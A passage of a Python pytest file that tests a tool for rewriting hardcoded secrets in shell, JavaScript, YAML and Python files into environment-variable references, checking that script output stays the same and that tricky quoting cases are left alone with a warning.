                      fingerprint="x", raw_value=secret)
    prompt = build_redacted_prompt([finding], tmp_path)
    assert secret not in prompt
    assert ("missed-by-gitleaks" not in prompt) is private
    if private:
        assert "GH=${GITHUB_TOKEN}" in apply_edits(str(path), [finding], [])


class TestShellContexts:
    """The rewritten script must print the same as before, with the key in the environment."""

    @pytest.mark.parametrize(
        "script",
        [
            "cat <<EOF\nk: '@'\nEOF\necho '@'",
            'cat <<-EOF\n\tk: "@" don\'t\n\tEOF\necho \'@\'',
            "x=\"$(echo '@')\"; echo \"$x\"",
            "x=$(echo \"a $(echo '@') b\"); echo $x",
            "echo \\' '@'",
            'echo "it\'s" \'@\' "\\"" \'@\'',
            "echo a#b '@' # it's @",
            "cat <<< '@'",
            "echo $((1 << 2)) '@'",
            "case a in a) echo '@';; esac",
            "f() { echo \"$1 @\"; }; f 'x'",
        ],
    )
    def test_output_is_the_same(self, tmp_path: Path, script: str) -> None:
        def run(text: str) -> str:
            env = {"T": TOKEN, "PATH": os.environ["PATH"]}
            done = subprocess.run(["bash", "-c", text], env=env, capture_output=True, text=True)
            assert done.returncode == 0, done.stderr
            return done.stdout

        before = script.replace("@", TOKEN)
        after = _rewrite(tmp_path, "a.sh", before)
        assert TOKEN not in after and run(after) == run(before)

    @pytest.mark.parametrize(
        "script",
        ["cat <<'EOF'\n@\nEOF\n", "cat <<\\EOF\n@\nEOF\n", "echo `echo '@'`\n", "echo $'@\\n'\n",
         "echo 'never closed @\n"],
    )
    def test_left_alone_with_a_warning(
        self, tmp_path: Path, script: str
    ) -> None:
        path, warnings = tmp_path / "a.sh", []
        path.write_text(script.replace("@", TOKEN))
        finding = _make_finding("SEC-001", "github", str(path), TOKEN)
        result = apply_edits(str(path), [finding], [], {"SEC-001": "T"}, warnings.append)
        assert result == path.read_text() and "by hand" in warnings[0]


@pytest.mark.parametrize(
    ("name", "source", "expected"),
    [
        ("a.js", "const r = /[//]/; f('@')", "const r = /[//]/; f(process.env.T)"),
        ("a.js", "x.split(/`/); f('@')", "x.split(/`/); f(process.env.T)"),
        ("a.js", "return /'/.test('@')", "return /'/.test(process.env.T)"),
        ("a.js", "a / b; f('@') / 2", "a / b; f(process.env.T) / 2"),
        ("a.js", "x = {'@': 1, 'b': '@'}", "x = {[process.env.T]: 1, 'b': process.env.T}"),
        ("a.js", "x = a ? '@' : b", "x = a ? process.env.T : b"),
        ("a.yml", "l: [@, b]\nm: {k: @}\n", 'l: ["${T}", b]\nm: {k: "${T}"}\n'),
        ("a.yml", "c: see [x] and @, ok\n", "c: see [x] and ${T}, ok\n"),
        (
            "a.py",
            "from __future__ import annotations\n{% if x %}\nk = '@'\n",
            'from __future__ import annotations\n\nimport os\n\n{% if x %}\nk = os.environ["T"]\n',
        ),
    ],
)
def test_more_contexts(tmp_path: Path, name: str, source: str, expected: str) -> None:
    result = _rewrite(tmp_path, name, source.replace("@", TOKEN))
    if name == "a.py":  # blank lines do not matter
        result, expected = (re.sub(r"\n+", "\n", t) for t in (result, expected))
    assert result == expected
